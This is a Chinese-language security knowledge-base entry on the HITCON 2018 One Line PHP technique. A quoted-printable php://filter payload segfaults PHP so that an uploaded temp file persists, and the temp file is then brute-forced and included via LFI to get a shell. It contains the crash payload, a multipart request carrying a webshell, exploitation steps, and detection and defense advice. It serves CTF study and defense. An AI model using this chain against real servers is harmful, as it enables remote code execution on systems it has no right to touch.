---
id: web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi
title: php://filter convert.quoted-printable-encode 崩溃驻留上传临时文件：爆破 /tmp/phpXXXXXX 后 LFI 包含 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-quoted-printable-crash-tmp-upload-persist-lfi
aliases:
- HITCON 2018 One Line PHP
- PHP 上传临时文件驻留
- quoted-printable-encode 崩溃
- lbchars_len 未初始化
- /tmp/phpXXXXXX 包含
- LFI to RCE 临时文件
tags:
- php
- lfi
- file-inclusion
- php-filter
- quoted-printable
- upload-temp-file
- segfault
- ctf
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: PHP < 7.4 与 PHP < 5.6.25（原文标记；按 7.x/5.x 分支理解；作者实测 7.1.3 崩溃、5.6.28 不崩溃）
verification:
  verified_by: verifier-V832
  verified_at: '2026-11-15T22:42:38+08:00'
  notes: 已对照原文与本地图 img/02.png（PHP 5.6.28 CLI 执行测试脚本未崩溃）核对：filter 源码、PHP_CONV_ERR_TOO_BIG 分支、lbchars_len 未初始化/整数溢出、memcpy(NULL) segfault、/tmp/phpXXXXXX 永久驻留与 HITCON 2018 一行题面均一致；图片外链 b3logfile.com 的 PHP 7.1.3 崩溃图已 404 无法读取。版本处理：已将原文「PHP<7.4 & PHP<5.6.25」写入 affected_versions 并注明按 7.x/5.x 分支理解、实测 5.6.28 不崩溃；具体修复边界未独立验证。核对中修正：爆破空间 2.17e9 与 [0-9A-Za-z] 字符集不符（36^6=2.17e9，62^6≈5.7e10），lbchars_len 来源表述按原文改为请求报文头 8 字节。未验证点：未复跑 PoC；爆破/包含最终步骤原文无截图。
---

## 一句话结论

PHP 的 `convert.quoted-printable-encode` 过滤器在不带 options 时 `lbchars_len` 未初始化、且存在整数溢出；向 `php://filter/convert.quoted-printable-encode/resource=data://` 提供高 ASCII 字节即可让 PHP segfault。利用崩溃会跳过请求结束时的清理，把同请求上传产生的 `/tmp/phpXXXXXX` 临时文件永久留在磁盘，之后爆破 6 位随机文件名并把路径交给 LFI 包含（文件首行构造为 `@<?php ...`）即可执行代码——HITCON 2018 One Line PHP Challenge 即此解法。

## 原理

- **PHP 上传临时文件生命周期**：文件上传时 PHP 把内容存为临时目录下的 `php` + 3~6 位随机串（`php[0-9A-Za-z]{3,6}`，常见 `/tmp/phpXXXXXX`），请求正常结束后若未被 move/rename 会被删除，存活约 30 秒；只有 PHP 非正常结束（崩溃）时临时文件才永久保留。
- **过滤器崩溃点**：`ext/standard/filters.c` 的 quoted-printable 编码在 `PHP_CONV_ERR_TOO_BIG` 分支里先 `new_out_buf_size = out_buf_size << 1`，正常情况下会因溢出/缩小进入重新分配分支；但当 `out_buf_size` 本身很小时会走 else 直接倍增分配。更关键的是 `php_conv_qprint_encode_ctor(..., 0, NULL, 0, ...)` 在无 options 时 `lbchars = NULL`，`inst->lbchars_len` 没有被赋值（未初始化，8 字节），而转换循环里 `if (ocnt < inst->lbchars_len + 1) { err = PHP_CONV_ERR_TOO_BIG; break; }` 用到了它。
- **整数溢出与可控长度**：`lbchars_len` 的值受请求中相邻 8 字节影响（未初始化的结构残留，原文称由请求报文头的 8 字节填充）；把它调到接近 `SIZE_MAX` 时 `lbchars_len + 1` 回绕成 0，条件不成立，代码继续执行 `memcpy(pd, inst->lbchars, inst->lbchars_len)`——`lbchars` 为 NULL 而长度可控，触发 segfault。由于 `resource` 内容不能含 `\x00`，构造值限定在 `\x01`-`\xff`；高 ASCII（>126）字节会进入 `line_ccnt < 4` 的换行分支，正是 `lbchars_len` 被使用的路径。
- **为什么能驻留**：PHP 进程段错误直接终止，不会执行 request shutdown 的临时文件删除逻辑，于是本请求已创建的上传临时文件保留下来；文件保留后不再受 30 秒窗口限制，可以慢慢确定随机文件名。
- **包含执行**：以 HITCON 2018 题面 `($_=@$_GET['orange']) && @substr(file($_)[0],0,6) === '@<?php' ? include($_) : highlight_file(__FILE__);` 为例，上传文件内容以 `@<?php` 开头，猜中 `/tmp/phpXXXXXX` 后作为 `orange` 传入，`file()` 读取首行满足判断，`include` 即执行上传内容。
- **版本**：原文称「PHP<7.4 & PHP<5.6.25 两种都可实现」，按分支理解为 PHP 7.x < 7.4、PHP 5.x < 5.6.25；其自身实测 PHP 7.1.3 崩溃、PHP 5.6.28（5.x 线、晚于 5.6.25）不崩溃，与分支边界一致，但具体修复版本未经独立验证。

## 触发条件

- 目标 PHP 版本落在崩溃影响范围（原文称 PHP<7.4 & PHP<5.6.25；实测 PHP 7.1.3 崩溃、5.6.28 不复现），且 `convert.quoted-printable-encode` 过滤器可用（默认）；
- 存在可包含任意路径的 LFI/`include($_GET[...])`，且能接受 `/tmp/phpXXXXXX` 路径；
- 能发起文件上传，上传临时目录为默认 `/tmp`（或已知路径），上传内容可控；
- 上传与触发崩溃在同一请求内（或崩溃请求发生时临时文件已创建）；
- 随机文件名可被爆破/枚举（崩溃后文件永久存在）。

## 利用步骤

1. 构造上传内容：首行以 `@<?php` 开头（HITCON 题面要求），随后写任意 PHP 代码（如 `system($_GET['c']);`）。
2. 在同一 HTTP 请求中：multipart 上传该文件，同时 GET/POST 参数 `orange=php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAA...%ff%ff...`（高 ASCII 字节序列，原文 PoC 长度约 60+）；`file($_)` 触发过滤器 → PHP segfault，上传临时文件保留。
3. 记录/枚举 `/tmp/phpXXXXXX`：6 位随机名（原文按 36 字符集估算空间约 2.17e9；若按 `[0-9A-Za-z]` 则为 62^6≈5.7e10），崩溃后文件永久存在，可多线程持续请求爆破；命中时 LFI 返回内容或产生副作用。
4. 猜中后请求 `?orange=/tmp/phpXXXXXX`；题面 `file()` 读到首行 `@<?php`，`include` 执行，RCE。
5. 通用场景可把第 2-4 步替换为：任意 LFI + 上传内容为 PHP 代码，崩溃驻留后直接包含临时文件。

## PoC

```text
# 崩溃 payload（原文）
php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAAAAAAAAAAAAAAAAAAAAA%ff%ff%ff%ff%ff%ff%ff%ffAAAAAAAAAAAAAAAAAAAAAAAA

# 单请求组合思路（伪代码）
POST /?orange=php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAA...%ff... HTTP/1.1
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="a.php"
Content-Type: application/octet-stream

@<?php system($_GET['c']); ?>
------x--
```

```text
# 崩溃后爆破临时文件并包含
GET /?orange=/tmp/phpAbC123 HTTP/1.1
```

说明：原文在 PHP 7.1.3 复现崩溃、PHP 5.6.28 未复现；未给出最终爆破/包含的完整脚本与截图，本题为 CTF 环境，PoC 未在本机复跑。

## 变体与关联

- 变体：用 `session.upload_progress` 写 session 文件再做条件竞争包含，见 [[web-php-file-inclusion-session-upload-progress-lfi-shell]]（不依赖崩溃，但需抢 cleanup 前包含）。
- 变体：同请求内用 `. /t*/*` 直接 source 上传临时文件，见 [[web-php-rce-regex-whitelist-glob-tmp-upload-exec]]（不需驻留，但要求命令执行能力）。
- 关联：[[web-php-file-inclusion-filter-chain-file-write-webshell]]、[[web-php-file-inclusion-php-filter-base64-source-read]]（php://filter 其它利用）、CVE-2016-7125（session.c 无效会话名解析，原文提及可注入任意会话数据名，PHP<5.6.25/7.0.10）。
- 边界：PHP 已修复或过滤器被禁用；上传临时目录不是 /tmp 或不可读；无法爆破随机名；LFI 对包含内容有额外前缀/过滤要求。

## 检测与防御

- 检测：请求中出现 `convert.quoted-printable-encode` + `data://` 与高 ASCII 字节串；PHP 进程 segfault 日志/核心转储；/tmp 出现遗留 `phpXXXXXX` 且被 Web 进程包含；对 `/tmp/php*` 的高频探测。
- 防御：升级 PHP；禁止把用户输入交给 `file()/include()`；上传临时目录改为不可预测且随请求清理（如 per-request 子目录、tmpfs + 定时清理）；WAF 拦截 `php://filter`、`convert.quoted-printable`、`data://`；限制 upload_tmp_dir 与 open_basedir；启用 PHP-FPM 进程崩溃告警。
